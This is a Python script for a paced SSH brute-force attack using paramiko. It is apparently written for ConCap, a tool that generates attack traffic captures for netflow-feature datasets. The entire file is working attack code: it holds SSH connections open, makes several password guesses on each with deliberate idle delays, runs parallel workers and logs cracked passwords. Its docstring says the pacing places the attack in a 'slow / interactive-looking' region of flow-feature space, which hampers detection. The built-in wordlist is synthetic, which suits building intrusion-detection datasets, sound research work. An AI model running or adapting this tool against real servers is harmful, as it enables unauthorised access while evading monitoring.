#!/usr/bin/env python3
"""
Paced SSH brute-force built on paramiko for ConCap.

Unlike hydra / medusa / ncrack / patator / sshpass, this deliberately holds ONE
TCP/SSH connection open and makes several auth attempts on it with a configurable
delay BETWEEN attempts. A delay greater than the flow exporter's activity
threshold (~5 s) but less than the flow idle-timeout (120 s) lands as genuine
*idle time* inside a single 5-tuple flow -> it populates idle_* / Idle Mean/Max
(CIC, rustiflow) and bidirectional_max_piat_ms (nfstream). This pushes the brute
force into the slow / interactive-looking region of netflow feature space that a
fast connect-per-guess tool can never reach.

Knobs (encoded in the scenario filenames):
  T = --threads            parallel worker connections           (flow arrival-rate axis)
  A = --attempts-per-conn  auth attempts packed onto ONE held connection
                           (each gap between them is one idle period in that flow)
  W = --delay              seconds slept between attempts on a connection
  K = --crack-at           1-based wordlist position holding the real password
                           (<=0 or > size  =>  password absent, never cracks)
  N = --wordlist-size      number of guesses generated (Nx<n> naming => never crack)

Keep (A-1)*W < ~110 so the whole connection stays inside one flow (the server's
LoginGraceTime is 120 s and the exporter idle-timeout is 120 s). A single gap
> 120 s SPLITS the flow instead -> that is the temporal-dispersion axis, not idle.

Exit code: 0 on success (cracked) or clean wordlist exhaustion (so ConCap runs
flow extraction on full, non-partial artifacts); non-zero only on hard errors
(e.g. the target never accepted a TCP/SSH connection).
"""
import argparse
import socket
import sys
import threading
import time

import paramiko

# Silence paramiko's own logging so attacker.log stays readable.
paramiko.util.log_to_file("/dev/null")


def log(msg):
    # One line per event; flush so ConCap's tee sees it live.
    print(msg, flush=True)


def make_wordlist(size, crack_at):
    """pw000001..pwNNNNNN with the real password "root" placed at position
    `crack_at` (1-based). crack_at <= 0 or > size => "root" absent (never cracks)."""
    return [
        "root" if (crack_at >= 1 and i == crack_at) else "pw%06d" % i
        for i in range(1, size + 1)
    ]


def try_on_held_connection(host, port, user, passwords, delay, connect_timeout):
    """Open ONE TCP/SSH connection and try `passwords` on it in order, sleeping
    `delay` seconds BETWEEN attempts (this is the idle gap inside the flow).

    Returns (cracked_password_or_None, num_tried). A returned None with
    num_tried < len(passwords) means the server closed the connection early
    (e.g. hit MaxAuthTries); the caller should reconnect for the remainder.
    Raises OSError/paramiko.SSHException if the connection could not be set up.
    """
    sock = socket.create_connection((host, port), timeout=connect_timeout)
    transport = paramiko.Transport(sock)
    transport.banner_timeout = 30
    transport.auth_timeout = 30
    # NOTE: intentionally NO transport.set_keepalive() -> no packets during the
    # sleep, so the gap shows up as clean idle time in the capture.
    try:
        transport.start_client(timeout=30)
        for idx, pw in enumerate(passwords):
            if idx > 0 and delay > 0:
                time.sleep(delay)  # <-- idle gap on the HELD connection
            try:
                transport.auth_password(user, pw)
                log("SUCCESS password=%s" % pw)
                return pw, idx + 1
            except paramiko.AuthenticationException:
                log("FAIL password=%s" % pw)
                if not transport.is_active():
                    # server dropped us (MaxAuthTries); reconnect for the rest
                    return None, idx + 1
        return None, len(passwords)
    finally:
        try:
            transport.close()
        except Exception:
            pass
        try:
            sock.close()
        except Exception:
            pass


def worker(name, host, port, user, chunk, attempts_per_conn, delay,
           connect_timeout, found_evt, found_box):
    """Process a slice of the wordlist: pull it in batches of
    `attempts_per_conn`, each batch on its own held connection."""
    i = 0
    while i < len(chunk) and not found_evt.is_set():
        batch = chunk[i:i + attempts_per_conn]
        try:
            cracked, tried = try_on_held_connection(
                host, port, user, batch, delay, connect_timeout)
        except (OSError, paramiko.SSHException) as e:
            log("CONNERR worker=%s: %s" % (name, e))
            time.sleep(1)
            # Retry this same batch once on a fresh connection.
            try:
                cracked, tried = try_on_held_connection(
                    host, port, user, batch, delay, connect_timeout)
            except (OSError, paramiko.SSHException) as e2:
                log("CONNERR worker=%s (retry): %s" % (name, e2))
                found_box.setdefault("connerr", 0)
                found_box["connerr"] += 1
                i += len(batch)
                continue
        if cracked is not None:
            found_box["password"] = cracked
            found_evt.set()
            return
        # `tried` may be < len(batch) if the server dropped us early; advance by
        # what was actually tried so the remainder is retried on a new connection.
        i += tried if tried else len(batch)


def main():
    ap = argparse.ArgumentParser(description="Paced paramiko SSH brute-force (ConCap)")
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=22)
    ap.add_argument("--user", default="root")
    ap.add_argument("--wordlist-size", type=int, default=50)
    ap.add_argument("--crack-at", type=int, default=0,
                    help="1-based position of the real password; <=0 => never cracks")
    ap.add_argument("--attempts-per-conn", type=int, default=1,
                    help="auth attempts packed onto one held connection")
    ap.add_argument("--delay", type=float, default=0.0,
                    help="seconds slept between attempts on a connection (the idle knob)")
    ap.add_argument("--threads", type=int, default=1)
    ap.add_argument("--connect-timeout", type=float, default=10.0)
    ap.add_argument("--dry-run", action="store_true",
                    help="print the plan and exit without connecting")
    args = ap.parse_args()

    passwords = make_wordlist(args.wordlist_size, args.crack_at)
    attempts_per_conn = max(1, args.attempts_per_conn)
    threads = max(1, args.threads)

    est_conn = -(-len(passwords) // attempts_per_conn)  # ceil
    est_flow_secs = (min(attempts_per_conn, len(passwords)) - 1) * args.delay
    log("PLAN host=%s user=%s size=%d crack_at=%d attempts_per_conn=%d delay=%.1fs "
        "threads=%d est_connections~=%d est_gap_per_flow~=%.0fs"
        % (args.host, args.user, len(passwords), args.crack_at, attempts_per_conn,
           args.delay, threads, est_conn, est_flow_secs))
    if est_flow_secs > 110:
        log("WARN (A-1)*delay=%.0fs exceeds ~110s: connection may exceed the 120s "
            "LoginGraceTime / idle-timeout and SPLIT into multiple flows rather "
            "than showing one idle period." % est_flow_secs)
    if args.dry_run:
        log("DRY-RUN: not connecting.")
        return 0

    # Split the wordlist into `threads` contiguous chunks (one held-connection
    # stream per worker) so each worker's flows are cleanly attributable.
    chunks = [passwords[t::threads] for t in range(threads)]
    found_evt = threading.Event()
    found_box = {}
    workers = []
    for t, chunk in enumerate(chunks):
        if not chunk:
            continue
        th = threading.Thread(
            target=worker,
            args=("w%d" % t, args.host, args.port, args.user, chunk,
                  attempts_per_conn, args.delay, args.connect_timeout,
                  found_evt, found_box),
            daemon=True,
        )
        th.start()
        workers.append(th)
    for th in workers:
        th.join()

    if "password" in found_box:
        log("RESULT cracked password=%s" % found_box["password"])
        return 0
    # No crack. Treat "exhausted the wordlist" as a completed attack (exit 0) so
    # ConCap runs flow extraction on the full capture. Only fail hard if we never
    # managed to talk to the target at all.
    if found_box.get("connerr", 0) >= est_conn and est_conn > 0:
        log("RESULT no connection succeeded (target unreachable?)")
        return 2
    log("RESULT exhausted wordlist, no valid password")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
